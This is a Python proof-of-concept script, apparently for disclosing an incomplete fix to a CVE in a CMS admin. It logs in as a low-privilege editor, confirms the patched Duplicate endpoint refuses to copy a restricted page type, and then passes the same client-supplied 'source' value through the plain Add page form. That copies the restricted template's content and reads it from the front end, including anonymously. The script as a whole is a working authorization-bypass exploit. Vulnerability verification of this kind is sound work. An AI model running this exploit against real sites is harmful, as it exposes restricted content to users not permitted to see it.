"""Proof: the CVE-2026-63003 fix checks `source` only in DuplicatePageForm.
The ordinary "Add page" form (AddPageForm) also takes a client-supplied `source`
(a page type to copy from) and copies all of its plugins without any view check.
editor (may edit only "Editor area") copies the page type "Board template",
which only director may view, and reads its content from the front end."""
import sys, re, random, string, urllib.request, urllib.parse, urllib.error, http.cookiejar

B = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:8000'
PW = 'Local-test-only-0001!'
MARK = 'RESTRICTED-TEMPLATE'

def fail(msg):
    print('FAIL:', msg); sys.exit(1)

class S:
    def __init__(self, user):
        self.cj = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj))
        if user:
            r = self.get('/en/admin/login/')[1]
            tok = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r).group(1)
            st, body = self.post('/en/admin/login/', {'csrfmiddlewaretoken': tok, 'username': user,
                                                       'password': PW, 'next': '/en/admin/'})
            if 'sessionid' not in [c.name for c in self.cj]:
                fail('login failed for ' + user)
    def csrf(self):
        return [c.value for c in self.cj if c.name == 'csrftoken'][0]
    def get(self, path):
        try:
            r = self.op.open(B + path); return r.status, r.read().decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode('utf-8', 'replace')
    def post(self, path, data):
        req = urllib.request.Request(B + path, urllib.parse.urlencode(data).encode(), headers={'Referer': B + path})
        try:
            r = self.op.open(req); return r.status, r.read().decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode('utf-8', 'replace')

ed = S('editor')

# Find the page editor may add below ("Editor area") and the page type choices offered there.
parent = None
for pid in range(1, 60):
    st, body = ed.get('/en/admin/cms/pagecontent/add/?parent_page=%d' % pid)
    if st == 200:
        parent, add_form = pid, body
        break
if parent is None:
    fail('editor cannot add a subpage anywhere')
m = re.search(r'<option value="(\d+)">\s*Board template\s*</option>', add_form)
if not m:
    fail('page type "Board template" not found')
src = m.group(1)
print('editor may add below page', parent, '; restricted page type id', src)

parent_path = 'editor-area'  # front-end path of "Editor area"
suffix = ''.join(random.choice(string.ascii_lowercase) for _ in range(8))

# CONTROL: the fixed endpoint (Duplicate) refuses to copy the restricted page type.
slug_c = 'ctl-' + suffix
st, body = ed.post('/en/admin/cms/pagecontent/%d/duplicate/?parent_page=%d' % (parent, parent),
                   {'csrfmiddlewaretoken': ed.csrf(), 'title': slug_c, 'slug': slug_c,
                    'source': src, 'parent_page': parent})
if 'You do not have permission to copy this page.' not in body:
    fail('control: duplicate was not rejected (status %s)' % st)
st, body = ed.get('/en/%s/%s/' % (parent_path, slug_c))
if MARK in body:
    fail('control: restricted content visible after rejected duplicate')
print('CONTROL OK: Duplicate of the restricted page type is rejected ("You do not have permission to copy this page.")')

# GAP: the same source through the plain "Add page" form is accepted and copied.
slug = 'leak-' + suffix
st, body = ed.post('/en/admin/cms/pagecontent/add/?parent_page=%d' % parent,
                   {'csrfmiddlewaretoken': ed.csrf(), 'title': slug, 'slug': slug,
                    'source': src, 'parent_page': parent})
print('add-page POST status', st)
st, body = ed.get('/en/%s/%s/' % (parent_path, slug))
leak = re.findall(MARK + r'[^<]*', body)
if st != 200 or not leak:
    fail('gap not shown (status %s)' % st)
print('editor reads copied restricted content:', leak[0])
st2, body2 = S(None).get('/en/%s/%s/' % (parent_path, slug))
if MARK in body2:
    print('(the copy is also readable anonymously)')
print('PROOF: OK')
sys.exit(0)
